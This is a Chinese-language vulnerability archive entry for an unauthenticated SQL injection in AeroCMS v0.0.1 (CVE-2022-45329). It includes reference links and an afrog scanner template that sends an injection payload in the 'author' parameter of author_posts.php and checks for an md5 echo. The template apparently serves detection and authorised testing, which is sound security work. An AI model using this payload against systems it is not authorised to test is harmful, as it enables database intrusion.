---
title: 'aero-cms-frontend-sql-injection: AeroCMS v0.0.1 前端sql注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: aerocms_project
product: AeroCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/aero-cms-frontend-sql-injection.yaml
biupoc_url: https://poc.biu.life/ti/co2FPXg-a7bRylBpHrpFwGQZJYkiJJNEJXekZDSCASQKI27FmtEKSH7uXbAEsjvhVigrQFplocmod4GWmqxjUP-Iu_ltkDB3gJ-F_5Z_FPsa_rUkmNLrdDz_buo
references:
- https://www.exploit-db.com/exploits/51022
- https://github.com/advisories/GHSA-c4f5-qmmp-6rxm
- https://www.exploit-db.com/exploits/51083
- https://nvd.nist.gov/vuln/detail/CVE-2022-45329
- https://github.com/advisories/ghsa-6q4m-r7w6-3f7x
- https://avd.aliyun.com/detail?id=AVD-2022-45329
- https://github.com/nu11secur1ty/CVE-nu11secur1ty/tree/main/vendors/MegaTKC/2021/AeroCMS-v0.0.1-SQLi
- https://www.vulncheck.com/advisories/aero-cms-sql-injection
---

# aero-cms-frontend-sql-injection: AeroCMS v0.0.1 前端sql注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/co2FPXg-a7bRylBpHrpFwGQZJYkiJJNEJXekZDSCASQKI27FmtEKSH7uXbAEsjvhVigrQFplocmod4GWmqxjUP-Iu_ltkDB3gJ-F_5Z_FPsa_rUkmNLrdDz_buo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AeroCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AeroCMS v0.0.1 被发现通过 \author_posts.php 中的“author”参数包含 SQL 注入漏洞。该漏洞使攻击者无需身份验证即可获得数据库管理员权限并访问数据库信息。

## PoC

```yaml
id: aero-cms-frontend-sql-injection

info:
  name: AeroCMS v0.0.1 前端sql注入漏洞
  author: daffainfo
  severity: high
  verified: false
  description: |-
    AeroCMS v0.0.1 被发现通过 \author_posts.php 中的“author”参数包含 SQL 注入漏洞。该漏洞使攻击者无需身份验证即可获得数据库管理员权限并访问数据库信息。
  reference:
    - https://github.com/MegaTKC/AeroCMS/issues/6
  tags: aero,sqli
  created: 2025/03/21

set:
  s1: randomInt(100000, 200000)
rules:
  r0:
    request:
      method: GET
      path: /author_posts.php?author=admin' AND (SELECT 9591 FROM (SELECT(md5({{s1}})))ONHE)-- jqaW&p_id=1
    expression: response.body.bcontains(bytes(substr(md5(string(s1)), 2, 28)))
expression: r0()
```

独立文件：[`pocs/2025/2025_aero-cms-frontend-sql-injection-aerocms-v0-0-1-前端sql注入漏洞.yaml`](../../pocs/2025/2025_aero-cms-frontend-sql-injection-aerocms-v0-0-1-前端sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/aero-cms-frontend-sql-injection.yaml
- https://www.exploit-db.com/exploits/51022
- https://github.com/advisories/GHSA-c4f5-qmmp-6rxm
- https://www.exploit-db.com/exploits/51083
- https://nvd.nist.gov/vuln/detail/CVE-2022-45329
- https://github.com/advisories/ghsa-6q4m-r7w6-3f7x
- https://avd.aliyun.com/detail?id=AVD-2022-45329
- https://github.com/nu11secur1ty/CVE-nu11secur1ty/tree/main/vendors/MegaTKC/2021/AeroCMS-v0.0.1-SQLi
- https://www.vulncheck.com/advisories/aero-cms-sql-injection
